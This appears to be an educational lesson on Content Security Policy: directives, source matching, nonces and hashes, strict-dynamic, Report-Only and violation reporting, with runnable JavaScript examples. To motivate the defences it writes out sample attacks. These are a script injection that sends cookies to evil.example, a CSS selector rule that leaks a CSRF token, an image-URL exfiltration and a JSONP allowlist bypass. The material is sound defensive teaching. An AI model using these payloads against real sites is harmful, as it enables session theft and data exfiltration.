---
summary: Content Security Policy (CSP) is a response header that tells the browser which scripts, styles, images, connections and embedders a page may use. You will learn how a policy is written and evaluated, how each major directive works, how nonces and hashes let you keep the few inline scripts you need, and why CSP is the strongest second line of defence against cross-site scripting.
difficulty: intermediate
minutes: 70
objectives:
  - Explain what CSP protects against, what it does not, and how it differs from CORS
  - Read a policy header and work out which directive (or default-src fallback) governs a given request
  - Configure script-src, style-src, img-src, media-src, connect-src and frame-ancestors for a realistic app
  - Choose between nonces, hashes and strict-dynamic to allow specific inline or loaded scripts without 'unsafe-inline'
  - Debug a blocked resource from its console message, violation event or report, and roll a policy out with Report-Only
---

## Introduction

Imagine a comment box on your site. Someone posts a comment containing `<script>fetch('https://evil.example/?c=' + document.cookie)</script>`, and a bug in your rendering code inserts that text into the page as HTML instead of escaping it. Every visitor who opens the page now runs the attacker's script, with full access to the page's data and the user's session. That is **cross-site scripting (XSS)**, covered in depth in [[b3-xss]].

The first line of defence is to never let untrusted text become markup: escape output, use frameworks that escape by default, sanitise any HTML you must accept. But that defence fails the moment one template, one `innerHTML` call or one third-party widget gets it wrong, and large applications have thousands of such places.

**Content Security Policy (CSP)** is the second line. The server sends a response header listing the places this page is allowed to get code and other resources from, and the browser refuses everything else. If the policy says scripts may only come from your own origin and from tags carrying a secret per-response token, the injected `<script>` above does not run: the attacker managed to put markup in the page, but the browser will not execute it. The bug still exists, but its worst consequence has been switched off.

A minimal policy looks like this:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
```

It says: by default, load resources only from this page's own origin; load scripts only from this origin; and never load plugin content. CSP also covers who may frame the page (a defence against [[b3-clickjacking]]), where the page may send network requests, and whether it may be loaded over plain HTTP. You will meet it in production headers of almost every large site, in security audits, in framework configuration (Next.js, Spring Security, Helmet for Express) and in frontend interviews.

## Before you start

- **Same-origin policy and origins** — what `https://shop.example:443` means as an origin and why `'self'` refers to it. See [[b3-same-origin]] and [[b3-origin-definition]].
- **XSS** — how injected markup turns into running script, and the stored, reflected and DOM-based variants. See [[b3-xss]].
- **HTTP headers** — how a server attaches headers to a response. See [[b3-http-headers]].
- **fetch** — enough to recognise the requests that `connect-src` governs. See [[b3-fetch]].

## The intuition

Think of the browser as a building's security desk and the page as a visitor list. Without CSP, the desk lets in anyone who shows up holding a page-shaped badge: if markup appears in the document, it is trusted. With CSP, the building owner (your server) hands the desk a list before anyone arrives: scripts only from these two suppliers, images from these three, nobody may photograph the lobby from outside. When the attacker slips a forged badge into the queue, the desk compares it with the list and turns it away.

The analogy has a limit worth knowing early. The desk checks **where** something comes from and **whether it carries the right token**, not whether its behaviour is harmful. If you put a host on the list that serves attacker-controllable code (a public CDN, an endpoint that echoes a callback name), the desk will wave that code through. CSP is only as strong as the list you write.

## How a policy is delivered and evaluated

A policy is a sequence of **directives** separated by semicolons. Each directive has a name and a list of **source expressions** separated by spaces:

```http
Content-Security-Policy: script-src 'self' https://cdn.example.com; img-src *
```

Here `script-src` is the directive name and `'self'` and `https://cdn.example.com` are its sources. Directive names are case-insensitive. Quoted keywords such as `'self'` must keep their single quotes, because an unquoted `self` would be read as a host name.

The browser applies the policy to the document whose response carried the header. Every time that document tries to load a script, image, font, stylesheet, frame or connection, or tries to execute inline code, the browser finds the relevant directive and checks the request against its sources. A request that matches is allowed. One that does not is blocked, logged in the console, dispatched as a `securitypolicyviolation` event on the document, and optionally reported to a server.

There are three ways a policy reaches the browser:

| Mechanism | What it does | Limits |
|---|---|---|
| `Content-Security-Policy` header | Enforces the policy | None; the normal choice |
| `Content-Security-Policy-Report-Only` header | Reports violations, blocks nothing | Not available as a meta tag |
| `<meta http-equiv="Content-Security-Policy" content="...">` | Enforces the policy for content parsed after the tag | Ignores `frame-ancestors`, `sandbox` and `report-uri`; cannot protect anything above it in the HTML |

The meta tag exists for static hosting where you cannot set headers. Place it as early in `<head>` as possible, and prefer the header whenever you control the server.

A response may carry **several policies**: multiple headers, or one header with comma-separated policies. The browser enforces every one of them, and a resource must pass all. That means adding a second policy can only make things stricter, never looser; you cannot "add an exception" by sending another header.

> [!IMPORTANT] CSP is not CORS
> The two are often confused because both mention origins. CSP is set by the page and restricts what **this page** may load and run. Cross-Origin Resource Sharing (CORS) is set by a server and controls whether **other origins' pages** may read its responses. A request can pass CORS and still be blocked by the page's own `connect-src`, and vice versa. See [[b3-cors]].

### Source expressions

Most directives take the same vocabulary of sources:

| Source | Matches |
|---|---|
| `'self'` | The document's own origin (scheme, host and port) |
| `'none'` | Nothing; must appear alone |
| `https://cdn.example.com` | That host over HTTPS (any port is not implied; the default port is) |
| `https://cdn.example.com/js/` | Only paths under `/js/` on that host |
| `https://*.example.com` | Any subdomain of `example.com`, but not `example.com` itself |
| `https:` | Any host over HTTPS (a scheme source) |
| `data:`, `blob:` | URLs with that scheme; never implied by `*` |
| `*` | Any URL with a network scheme (`http`, `https` and, for `connect-src`, `ws`/`wss`) |
| `'nonce-…'`, `'sha256-…'` | Specific inline or loaded scripts and styles (taught below) |
| `'unsafe-inline'`, `'unsafe-eval'` | Re-enable inline code and string evaluation; weaken the policy |

Two details catch people. A host source without a scheme, such as `cdn.example.com`, matches that host using the page's own scheme, and an `http:` page's sources are also allowed to load over `https:` (an upgrade is always permitted, a downgrade never). And path matching is bypassed after a redirect: if `https://cdn.example.com/js/` is allowed and that URL redirects to `https://cdn.example.com/other/`, the browser only checks the host of the redirect target, so attackers cannot learn cross-origin paths through redirects.

## CSP Directives {#b3-csp-directives}

A **directive** is one rule in a policy: a name saying what kind of activity it governs, followed by the sources allowed for that activity. CSP Level 3 (the current W3C specification, implemented by all evergreen browsers with small differences) groups directives into families, and the family decides how the directive behaves.

**Fetch directives** govern where a kind of resource may be loaded from. They are the majority: `script-src`, `style-src`, `img-src`, `font-src`, `media-src`, `connect-src`, `object-src`, `frame-src`, `worker-src`, `manifest-src` and `child-src`. Their shared feature is the **`default-src` fallback**: if a fetch directive is absent, the browser uses `default-src` instead. Some have finer-grained relatives that fall back to them in turn: `script-src-elem` (for `<script>` elements) and `script-src-attr` (for inline event handlers) fall back to `script-src`, and `style-src-elem` and `style-src-attr` fall back to `style-src`. `worker-src` falls back to `child-src`, then `script-src`, then `default-src`.

**Document directives** describe properties of the document itself: `base-uri` restricts what `<base href>` may be set to, and `sandbox` applies iframe-style sandbox restrictions to the page.

**Navigation directives** govern where the document may go or who may contain it: `form-action` restricts form submission targets, and `frame-ancestors` restricts which pages may embed this one.

**Reporting directives** say where to send violation reports: `report-uri` (older, widely supported) and `report-to` (newer, uses the Reporting API).

Finally, a few directives stand alone: `upgrade-insecure-requests` (rewrite `http:` subresource URLs on this page to `https:` before fetching) and `require-trusted-types-for 'script'` (taught in the deployment lesson).

The crucial practical fact: **only fetch directives fall back to `default-src`**. `frame-ancestors`, `form-action` and `base-uri` have no fallback, so `default-src 'self'` does nothing to stop your page being framed, and does nothing to stop an injected `<base href="https://evil.example/">` from redirecting every relative script URL to the attacker. You must write those directives explicitly.

The following program models how a browser picks the governing directive. It also shows another rule: if a directive appears twice in one policy, the first occurrence wins and the second is ignored, which is why you cannot "append" a looser `script-src` to a policy.

```js title="effective-directive.js"
// A tiny model of how a browser picks the directive for a request:
// a specific fetch directive wins, otherwise default-src applies.
function parseCsp(header) {
  const policy = new Map();
  for (const part of header.split(';')) {
    const [name, ...sources] = part.trim().split(/\s+/);
    if (name && !policy.has(name.toLowerCase())) {
      policy.set(name.toLowerCase(), sources); // duplicates: the first one wins
    }
  }
  return policy;
}

// Only fetch directives fall back to default-src. frame-ancestors, base-uri and
// form-action are navigation/document directives with no fallback.
const FETCH_DIRECTIVES = new Set(['script-src', 'style-src', 'img-src', 'connect-src',
  'font-src', 'media-src', 'object-src', 'frame-src', 'manifest-src']);

function effectiveSources(policy, directive) {
  if (policy.has(directive)) return { from: directive, sources: policy.get(directive) };
  if (FETCH_DIRECTIVES.has(directive) && policy.has('default-src')) return { from: 'default-src', sources: policy.get('default-src') };
  return { from: '(none)', sources: ['*'] }; // no directive: no restriction
}

const header = "default-src 'self'; img-src 'self' https://images.example; "
  + "script-src 'self'; script-src https://evil.example";
const policy = parseCsp(header);

for (const d of ['img-src', 'script-src', 'connect-src', 'frame-ancestors']) {
  const { from, sources } = effectiveSources(policy, d);
  console.log(`${d.padEnd(16)} <- ${from.padEnd(11)} ${sources.join(' ')}`);
}
```

```output
img-src          <- img-src     'self' https://images.example
script-src       <- script-src  'self'
connect-src      <- default-src 'self'
frame-ancestors  <- (none)      *
```

Read the output line by line. `img-src` is present, so it is used and `default-src` is irrelevant for images; note that a specific directive **replaces** `default-src`, it does not add to it, so if images should also come from `'self'` you must repeat `'self'`. `script-src` appears twice, and the second, attacker-friendly copy is ignored. `connect-src` is missing, so requests fall back to `'self'`. `frame-ancestors` is missing and has no fallback, so any site may frame this page. The model is simplified (it omits the `-elem`/`-attr` and worker chains), but those four outcomes are exactly what a browser does.

A sensible base for most applications therefore starts strict and opens only what is needed:

```http
Content-Security-Policy:
  default-src 'self';
  object-src 'none';
  base-uri 'none';
  form-action 'self';
  frame-ancestors 'none'
```

Headers are written on one line in practice; line breaks here are for reading. `object-src 'none'` disables `<object>` and `<embed>`, which historically loaded plugins capable of running script and today serve no purpose in most apps.

## script-src {#b3-csp-script-src}

`script-src` decides which JavaScript the page may execute. It is the directive that makes CSP an XSS defence: almost every XSS payload ends in script execution, so if `script-src` is tight, injected markup is mostly inert. Everything else in a policy is secondary.

`script-src` governs four separate things, and a strong policy must handle all of them:

1. **External scripts** — `<script src="…">`, module imports, `importScripts` inside workers (when `worker-src` does not apply). These are checked against host, scheme, nonce and hash sources.
2. **Inline scripts** — `<script>` elements with a body. Blocked unless a nonce or hash matches, or `'unsafe-inline'` is present.
3. **Inline event handlers and `javascript:` URLs** — `onclick="…"`, `<a href="javascript:…">`. Blocked unless `'unsafe-inline'` (or `'unsafe-hashes'` with a matching hash) is present.
4. **String-to-code evaluation** — `eval()`, `new Function()`, `setTimeout('code')`, `setInterval('code')`. Blocked unless `'unsafe-eval'` is present.

Items 2–4 are where injected code lives. An attacker who can inject HTML can add an inline script or an `onerror` handler far more easily than they can get a file onto a host you trust. That is why the default behaviour, once any `script-src` (or `default-src`) is present, is to block all inline code and `eval`.

### The keywords and what they cost

**`'unsafe-inline'`** allows every inline script and handler on the page. Since an injected script is also inline, this restores most of the XSS exposure CSP was meant to remove. Its name is a warning, not a formality. There is one useful twist: if a policy contains a nonce or hash source, browsers that understand nonces (CSP Level 2 onward) **ignore** `'unsafe-inline'`. Strict policies sometimes include it deliberately as a fallback for very old browsers that do not understand nonces; modern browsers ignore it.

**`'unsafe-eval'`** allows `eval` and its relatives. It is less catastrophic than `'unsafe-inline'`, but it re-opens DOM-based XSS paths where attacker-controlled strings reach `eval` or a string-argument `setTimeout`. Some older template engines and libraries that compile code at runtime need it; modern React, Vue and Angular production builds do not. **`'wasm-unsafe-eval'`** is a narrower keyword that allows compiling WebAssembly without allowing JavaScript `eval`.

**Host allowlists** such as `https://cdn.example.com` look safe but are the weak point of many real policies. A 2016 Google study ("CSP Is Dead, Long Live CSP", Weichselbaum et al.) found that the large majority of allowlist-based policies it examined could be bypassed, because an allowed host served something an attacker could abuse: a JSONP endpoint that wraps attacker-chosen text in a callback (`/api?callback=alert(1)//`), or an old version of a framework such as AngularJS that executes expressions written in HTML attributes. If you allow a whole public CDN, you allow every file on it.

**`'strict-dynamic'`** is the modern answer. With it, the browser ignores host allowlists and `'self'` in `script-src`, and instead trusts only scripts that carry a valid nonce or hash, **plus any script those trusted scripts create** with `document.createElement('script')`. Trust flows from the scripts you deliberately approved to the scripts they load, so a tag manager or bundler chunk loader keeps working without you listing every host it might use. Scripts inserted by the HTML parser (including through `document.write`) do not inherit trust, which keeps injected markup out.

### A strict script policy

The policy recommended by browser security teams (often called a **strict CSP**) is:

```http
Content-Security-Policy:
  script-src 'nonce-{RANDOM}' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none'
```

It looks contradictory, so read it from the browser's point of view. A modern browser sees a nonce and `'strict-dynamic'`, so it ignores `https:` and `'unsafe-inline'`: only nonce-carrying scripts and their descendants run. A browser that knows nonces but not `'strict-dynamic'` (CSP Level 2) ignores `'unsafe-inline'` but uses `https:`, so it still blocks inline injection. An ancient browser with only CSP Level 1 falls back to `https:` plus `'unsafe-inline'`, which is weak but does not break the site. Every evergreen browser today is in the first group; the extra sources are backward-compatibility padding.

`base-uri 'none'` is part of the recipe because a nonce does not protect against an injected `<base>` tag: a trusted `<script nonce="…" src="/app.js">` would quietly load `/app.js` from the attacker's host.

> [!MISTAKE] Allowing a source "just for now"
> When a widget breaks, the quickest fix is `script-src 'self' 'unsafe-inline' 'unsafe-eval' *`. That policy passes every scanner that only checks whether a CSP header exists, and stops almost nothing. Fix the breakage with a nonce, a hash or a specific host instead, and keep `'unsafe-inline'` out of `script-src`.

## Inline Script Restrictions {#b3-csp-inline-scripts}

**Inline script** means JavaScript written directly in the HTML document instead of loaded from a separate URL. CSP treats it with suspicion because, from the browser's point of view, there is no difference between inline code your server meant to send and inline code an attacker smuggled in through an injection bug. Both are text inside the same response. An external script at least has a URL that can be compared with a list; an inline script has nothing to check, unless you give it something (a nonce or hash).

Once a policy has a `script-src` or `default-src` without `'unsafe-inline'`, these forms are all blocked:

```html
<!-- 1. Inline script element -->
<script>window.config = { theme: 'dark' };</script>

<!-- 2. Inline event handler attributes -->
<button onclick="save()">Save</button>
<img src="x" onerror="report()">

<!-- 3. javascript: URLs -->
<a href="javascript:openMenu()">Menu</a>
```

And these runtime calls throw an `EvalError` (or, for timer strings, are silently ignored with a console message):

```js
eval('2 + 2');
new Function('a', 'b', 'return a + b');
setTimeout('tick()', 100);
```

In a browser, the console shows a message naming the violated directive, for example that executing inline script violates the `script-src` directive and that a nonce, hash or `'unsafe-inline'` is required. The exact wording differs between browsers. These snippets are not run here because they need a page with a policy applied.

### Rewriting code to comply

The cleanest fix is to stop writing inline code at all, which also tends to improve code organisation. Move script bodies into files, and replace attribute handlers with `addEventListener`:

```html
<button id="save">Save</button>
<script src="/js/save.js"></script>
```

```js title="save.js"
// Attach behaviour from a file the policy allows, instead of an onclick attribute.
document.getElementById('save').addEventListener('click', () => {
  console.log('saving');
});
```

Replace `eval`-style code with real functions: `setTimeout(tick, 100)` instead of `setTimeout('tick()', 100)`, `JSON.parse` instead of `eval` for data. Data the server wants to hand to the client can go in a non-executing element that CSP does not treat as script:

```html
<script type="application/json" id="boot">{"userId":"123","theme":"dark"}</script>
```

```js
const boot = JSON.parse(document.getElementById('boot').textContent);
```

A `<script>` element with a type the browser does not execute (such as `application/json`) is a data block, so CSP does not block it. You must still escape `<` in the JSON (for example as `<`) so a value containing `</script>` cannot close the element early.

### When inline is unavoidable

Server-rendered frameworks often emit small inline scripts: hydration data, a theme-flash prevention snippet, a chunk loader. For those you have two tools, taught in the next section: a **nonce** for pages rendered per request, and a **hash** for fixed content. For inline event handlers specifically, CSP Level 3 has `'unsafe-hashes'`, which lets a hash source match the text of an event-handler attribute. It exists for migrating legacy pages and is still weaker than removing the handler, because the same handler text can be reused by an attacker on any element.

## Nonces & Hashes {#b3-csp-nonces-hashes}

**Nonces** and **hashes** let a policy say "this particular inline script is mine" without allowing inline script in general. A nonce identifies a script by a secret token the server places on it; a hash identifies it by the exact bytes of its content.

### Nonces

A **nonce** ("number used once") is a random value the server generates for **each response**. It appears in the header and on every script tag the server intends to run:

```http
Content-Security-Policy: script-src 'nonce-k3Jd9Qz1xP0aV7Lm2Rt8Yw==' 'strict-dynamic'
```

```html
<script nonce="k3Jd9Qz1xP0aV7Lm2Rt8Yw==">
  window.__BOOT__ = { userId: '123' };
</script>
<script nonce="k3Jd9Qz1xP0aV7Lm2Rt8Yw==" src="/assets/app.js"></script>
```

The security argument is short: an attacker who injects markup into the page cannot know the nonce, because it was generated fresh for this response and appears nowhere they can read before the injection happens. Their `<script>` carries no nonce or a wrong one, so it is blocked. Three properties are required for that argument to hold:

- **Unpredictable**: generate it with a cryptographically secure random generator, at least 128 bits, base64-encoded (`crypto.randomBytes(16).toString('base64')` in Node.js, `SecureRandom` in Java).
- **Fresh per response**: a nonce that is reused across responses can be learned once and replayed. This is the main conflict with caching: if a CDN caches the HTML, every visitor gets the same nonce. Pages served from a shared cache should use hashes instead, or the cache must vary the nonce.
- **Applied by the server, never copied from input**: never add a nonce to markup that came from users.

Browsers also hide the nonce from page content: the `nonce` attribute reads as empty through `getAttribute` and CSS selectors cannot match it, while the `element.nonce` property still returns it to script. This blocks tricks that try to steal a nonce with injected CSS.

### Hashes

A **hash source** is the base64-encoded SHA-256, SHA-384 or SHA-512 digest of a script's text, in the form `'sha256-<base64>'`. The browser hashes every inline script it meets and runs it only if the digest is listed. Hashes suit static pages and content that never changes per request, where you can compute the digest at build time. The digest covers the exact characters between `<script>` and `</script>`, so every space and newline matters:

```js title="csp-hash.js"
// The hash covers the exact text between <script> and </script>, whitespace included.
async function cspHash(scriptText) {
  const bytes = new TextEncoder().encode(scriptText);
  const digest = await crypto.subtle.digest('SHA-256', bytes);
  const base64 = btoa(String.fromCharCode(...new Uint8Array(digest)));
  return `'sha256-${base64}'`;
}

async function main() {
  console.log(await cspHash("console.log('hello')"));
  console.log(await cspHash("console.log('hello') "));   // one trailing space
  console.log(await cspHash("\n  console.log('hello')\n"));
}

main();
```

```output
'sha256-RiiZMt4WBEeSYPAXi7o6X3AZ0TOyY+/BOcmhjYVr6/E='
'sha256-6ezK3o1dDnHbyd9ZgBLo9XVYdu9J/kMTm1lpwAycDHo='
'sha256-m7KCi9WjZhYYm+HiMUPWZxAJvbAJQemTT+3Wm/DuAzU='
```

The three scripts behave identically but have completely different hashes. That is a feature (any edit by an attacker changes the hash) and a maintenance hazard (a formatter that reindents your HTML breaks the policy). Compute hashes from the final built HTML, not from source templates. Browsers print the expected hash in the console message when they block an inline script, which is a handy way to check your build step.

CSP Level 3 also allows a hash to approve an **external** script when the `<script>` tag carries a matching `integrity` attribute (Subresource Integrity). Browser support for that form has lagged behind inline hashes, so check current support before depending on it.

### Choosing between them

| | Nonce | Hash |
|---|---|---|
| Identifies a script by | Secret token on the tag | Exact content |
| Needs per-request server work | Yes, generate and inject | No, computed at build time |
| Works with cached or static HTML | Only if each response gets its own nonce | Yes |
| Survives content changes | Yes | No, recompute on every change |
| Approves external `src` scripts | Yes | Only with `integrity`, limited support |

Both combine with `'strict-dynamic'`: approve your bootstrap script by nonce or hash, and it may load the rest.

## style-src {#b3-csp-style-src}

`style-src` controls which stylesheets may be applied: `<link rel="stylesheet">` URLs, `<style>` elements, `style="…"` attributes, and `@import` inside CSS. Its rules mirror `script-src`: external sheets are checked against host sources, nonces and hashes; inline `<style>` blocks and `style` attributes are blocked unless a nonce or hash matches or `'unsafe-inline'` is present. `style-src-elem` (for `<style>` and `<link>`) and `style-src-attr` (for `style` attributes) let you treat the two differently.

Why restrict CSS at all, when it cannot run JavaScript in modern browsers? Because injected CSS can still do damage. Attribute selectors can leak data one character at a time: a rule like `input[name=csrf][value^="a"] { background: url(https://evil.example/a) }` makes the browser request a URL only if the token starts with `a`, and a set of such rules can reconstruct a secret. Injected CSS can also overlay fake content, hide warnings or reposition buttons to trick users. These attacks are less severe than script execution, which is why many production policies accept `style-src 'self' 'unsafe-inline'` as a trade-off while keeping `script-src` strict.

The trade-off is often forced by tooling. CSS-in-JS libraries that inject `<style>` elements at runtime, some component libraries, and animation libraries that write `style` attributes all need inline styles. Note an important distinction: setting styles **through the CSS Object Model (CSSOM)** is not blocked.

```js
const box = document.querySelector('.box');
box.style.transform = 'translateX(10px)';   // allowed: CSSOM property assignment
box.setAttribute('style', 'color: red');    // blocked without 'unsafe-inline' (or style-src-attr)
```

React's `style={{ … }}` prop sets properties through the CSSOM on the client, so it works under a strict `style-src`. Server-rendered HTML, however, contains literal `style="…"` attributes, which a strict `style-src-attr` would block on first paint. Libraries that inject `<style>` elements usually accept a nonce option so you can pass the per-request nonce through. If you can't eliminate inline styles, keep `'unsafe-inline'` in `style-src` only, and know that you are accepting CSS injection risk, not script risk.

## img-src & media-src {#b3-csp-img-src}

`img-src` controls where images may be loaded from: `<img>`, `<picture>` sources, CSS `background-image` and other `url()` images, favicons, and image elements inside SVG. `media-src` does the same for `<audio>`, `<video>` and `<track>` (subtitle files). Both are fetch directives, so they fall back to `default-src` when absent.

Typical values reflect where real apps keep media:

```http
img-src 'self' data: https://images.examplecdn.com https://*.gravatar.com;
media-src 'self' https://video.examplecdn.com blob:
```

Each source here is there for a concrete reason. `data:` allows inline `data:image/...` URLs, which build tools often emit for small icons; it is not implied by `*` or `'self'`, so it must be listed if you need it. `blob:` in `media-src` allows `URL.createObjectURL` streams, which media players using Media Source Extensions rely on. Listing specific CDN hosts is better than `https:`, but for images the difference is smaller than for scripts.

That last point needs explaining honestly. An image cannot execute code, so a loose `img-src` does not enable XSS. The risks it does affect are tracking pixels and **data exfiltration**: an injected `<img src="https://evil.example/?leak=...">` carries data out in its URL. A tight `img-src` makes that particular channel harder, but it is not a reliable exfiltration barrier on its own, because a page has many other ways to send data (navigation via links and `window.location`, which no fetch directive governs; DNS prefetching; WebRTC in some browsers). Restrict `img-src` sensibly, but treat a strict `script-src` as the real protection.

A common breakage after enforcing CSP is user-generated content: avatars from a third-party identity provider, images pasted into a rich-text editor as `data:` URLs, Open Graph previews from arbitrary hosts. For arbitrary user images, a typical pattern is to proxy them through your own image service, so `img-src` can stay `'self'` plus your CDN.

## connect-src {#b3-csp-connect-src}

`connect-src` restricts the URLs that **script can open connections to**: `fetch()`, `XMLHttpRequest`, `WebSocket`, `EventSource` (server-sent events), `navigator.sendBeacon()`, and the `ping` attribute of links. If your frontend calls an API on another origin, that origin must appear here, or in `default-src` when `connect-src` is absent.

```http
connect-src 'self' https://api.example.com wss://realtime.example.com https://o123.ingest.sentry.io
```

Each entry corresponds to a part of the app: the REST API, the WebSocket server, and an error-reporting service. Missing any of them causes a failure that looks like a network problem. When a `fetch` is blocked by CSP, it rejects with a `TypeError` (in Chrome, "Failed to fetch"), exactly the error you would get for an offline network or a CORS failure, so the console's CSP message is the reliable clue. A blocked `WebSocket` either throws when constructed or fails with an `error` event, depending on browser and version; in both cases the console names `connect-src`.

WebSocket URLs use `ws:` and `wss:` schemes. Under CSP Level 3, `'self'` also matches `ws:`/`wss:` on the page's own host, and recent browsers implement this, but older Safari versions did not. Listing the `wss://` origin explicitly is the portable choice.

The security value of `connect-src` is limiting where a successful attacker can send stolen data with `fetch` and where compromised code can load more instructions from. As with images, it does not close every exfiltration channel, but it closes the most convenient one. It also documents, in one place, every backend the frontend talks to, which makes reviews of third-party additions easier.

`connect-src` is unrelated to CORS. CSP asks "may this page send a request to that origin?"; CORS asks "may this page read that origin's response?". Calling `https://api.example.com` from `https://app.example.com` needs both: the page's `connect-src` must list the API, and the API must answer with the right `Access-Control-Allow-Origin`.

## frame-ancestors {#b3-csp-frame-ancestors}

`frame-ancestors` controls **which pages may embed this page** in an `<iframe>`, `<frame>`, `<object>` or `<embed>`. It protects against **clickjacking**: an attacker's page loads your page in an invisible frame and positions it so the user's click on an innocent-looking button lands on your "Delete account" or "Confirm payment" button instead. See [[b3-clickjacking]] for the attack itself.

```http
Content-Security-Policy: frame-ancestors 'none'
Content-Security-Policy: frame-ancestors 'self'
Content-Security-Policy: frame-ancestors 'self' https://partner.example.com
```

`'none'` forbids all framing, the right default for login, account and payment pages. `'self'` allows only same-origin framing. A host list allows specific embedders, which a widget meant to live inside partner sites needs.

It differs from most of CSP in three ways that are worth memorising:

1. **Direction**: it restricts who may contain *this* page, not what this page loads. The opposite directive, `frame-src`, controls which URLs this page may load *into* its own frames.
2. **Every ancestor is checked**: if your page sits inside a frame that is inside another frame, each ancestor in the chain must match. An allowed partner cannot re-embed you on a disallowed site.
3. **No fallback and no meta tag**: it does not fall back to `default-src`, and browsers ignore it in a `<meta>` policy, because by the time the meta tag is parsed the page is already rendering inside the frame. It must be sent as a header.

`frame-ancestors` replaces the older **`X-Frame-Options`** header, whose values `DENY` and `SAMEORIGIN` correspond to `'none'` and `'self'`. `X-Frame-Options` cannot express a list of allowed origins (its `ALLOW-FROM` value was never supported by Chrome or Safari and is obsolete). When a response carries both, browsers that support `frame-ancestors` use it and ignore `X-Frame-Options`. Sending both is still common for very old clients and costs nothing.

When framing is blocked, the frame shows the browser's error page and the console reports the refusal in the *embedding* page's console, not the framed page's. Note also that `frame-ancestors` in a Report-Only policy reports but does not block.

## Content-Security-Policy-Report-Only {#b3-csp-report-only}

`Content-Security-Policy-Report-Only` is a second header with the same syntax as `Content-Security-Policy`, but the browser **does not block anything**: it evaluates every request and inline script against the policy and reports what *would* have been blocked. It exists because tightening a policy on a live site is risky; one forgotten analytics host or inline snippet breaks a feature for every user. Report-Only lets you observe real traffic first.

Both headers can be sent at once, which is the normal state of a mature deployment: enforce the policy you trust, and trial the stricter next version in Report-Only.

```http
Content-Security-Policy: script-src 'nonce-abc123' 'strict-dynamic'; object-src 'none'; base-uri 'none'
Content-Security-Policy-Report-Only: default-src 'self'; img-src 'self' https://images.examplecdn.com; report-to csp
Reporting-Endpoints: csp="https://example.com/csp-reports"
```

### Where reports go

Violations surface in three places. The **console** of the user's browser, useful while developing. A **`securitypolicyviolation` event** dispatched on the document, which page script can listen for:

```js
document.addEventListener('securitypolicyviolation', (e) => {
  console.log(e.effectiveDirective, e.blockedURI, e.disposition); // 'report' or 'enforce'
});
```

And a **report sent to a server**, which is what makes Report-Only useful at scale. There are two reporting mechanisms:

- **`report-uri <url>`** (CSP Level 2): the browser POSTs a JSON body with content type `application/csp-report`, shaped like `{"csp-report": {"document-uri": …, "blocked-uri": …, "violated-directive": …, "effective-directive": …, "original-policy": …, "disposition": "report"}}`. It is deprecated in the specification but still supported by every major browser.
- **`report-to <group-name>`** (CSP Level 3): the name refers to an endpoint declared in the `Reporting-Endpoints` header. Reports are sent through the Reporting API with content type `application/reports+json`, as an array of objects with `"type": "csp-violation"` and a `body` using camelCase fields (`documentURL`, `blockedURL`, `effectiveDirective`, `disposition`, `sample`). Chromium-based browsers support it; support in other browsers has arrived later and differs, so check current status.

Because support differs, production policies commonly include **both** directives: browsers that understand `report-to` use it and ignore `report-uri`, and the rest use `report-uri`. Adding `'report-sample'` to `script-src` or `style-src` asks the browser to include the first 40 characters of a blocked inline script or style in the report, which helps identify it.

### Reading reports

Reports are noisy. Browser extensions inject scripts and styles into pages and trigger violations you cannot fix; corporate proxies and malware rewrite HTML; old browsers report oddly. Report-Only is only useful if you aggregate and filter. This sketch groups reports by directive and blocked origin and drops extension noise, which is the first thing a report dashboard does:

```js title="triage-reports.js"
// Group CSP violation reports so the noisy ones (extensions) don't hide real gaps.
const reports = [
  { effectiveDirective: 'script-src-elem', blockedURL: 'https://cdn.analytics.example/a.js',
    sourceFile: 'https://shop.example/checkout' },
  { effectiveDirective: 'script-src-elem', blockedURL: 'https://cdn.analytics.example/a.js',
    sourceFile: 'https://shop.example/' },
  { effectiveDirective: 'script-src-elem', blockedURL: 'inline',
    sourceFile: 'https://shop.example/' },
  { effectiveDirective: 'img-src', blockedURL: 'https://tracker.example/p.gif',
    sourceFile: 'https://shop.example/' },
  { effectiveDirective: 'script-src-elem', blockedURL: 'chrome-extension',
    sourceFile: 'chrome-extension://abc/inject.js' },
];

function isExtensionNoise(r) {
  return /^(chrome|moz|safari(-web)?)-extension/.test(r.blockedURL)
    || /^(chrome|moz|safari(-web)?)-extension:/.test(r.sourceFile);
}

function originOf(url) {
  try { return new URL(url).origin; } catch { return url; } // 'inline', 'eval'
}

const counts = new Map();
for (const r of reports) {
  if (isExtensionNoise(r)) continue;
  const key = `${r.effectiveDirective}  ${originOf(r.blockedURL)}`;
  counts.set(key, (counts.get(key) ?? 0) + 1);
}

for (const [key, n] of [...counts].sort((a, b) => b[1] - a[1])) {
  console.log(`${String(n).padStart(3)}  ${key}`);
}
```

```output
  2  script-src-elem  https://cdn.analytics.example
  1  script-src-elem  inline
  1  img-src  https://tracker.example
```

The output is a to-do list: decide whether the analytics script belongs in the policy, find the inline script on the home page and give it a nonce or move it to a file, and decide whether the tracking pixel should exist at all. The report endpoint is a public, unauthenticated URL that anyone can POST to, so rate-limit it, cap body size and treat report content as untrusted input.

The main failure of Report-Only is organisational: teams deploy it, never look at the reports, and never switch to enforcement. A Report-Only policy protects nobody. Give it an owner and an end date. The full rollout process is in [[b3-csp-deployment]].

## How it works internally

When the browser receives a document response, it parses every CSP header into a list of policies, each tagged with a **disposition** of `enforce` or `report`, and attaches the list to the new document before any of its HTML is parsed. Meta-tag policies are added to the list when the parser reaches them.

From then on, CSP is consulted at two kinds of moments. **Before a fetch**, the browser's fetch algorithm determines the request's destination (`script`, `style`, `image`, `font`, `audio`, `video`, `track`, empty for `fetch()`, and so on), maps it to the effective directive, and matches the URL against its sources. If the URL redirects, the redirect target is checked again (with the path-ignoring rule described earlier). **Before execution of inline code**, the HTML parser and the script and style machinery ask whether an inline block, event handler, `javascript:` navigation or string evaluation is allowed, checking nonces, hashes and keywords.

For each policy in the list the check returns allowed or violated. A violation in a `report` policy produces a report and lets the action continue; a violation in an `enforce` policy produces a report and blocks it. The action proceeds only if no enforced policy blocks it.

```mermaid title="What the browser does with one request"
flowchart TD
  A["Page requests a resource or runs inline code"] --> B["Find effective directive"]
  B --> C{"Directive or default-src present?"}
  C -- no --> OK["Allowed"]
  C -- yes --> D{"URL, nonce or hash matches a source?"}
  D -- yes --> OK
  D -- no --> E["Fire securitypolicyviolation, send report"]
  E --> F{"Policy disposition"}
  F -- report --> OK
  F -- enforce --> X["Blocked"]
```

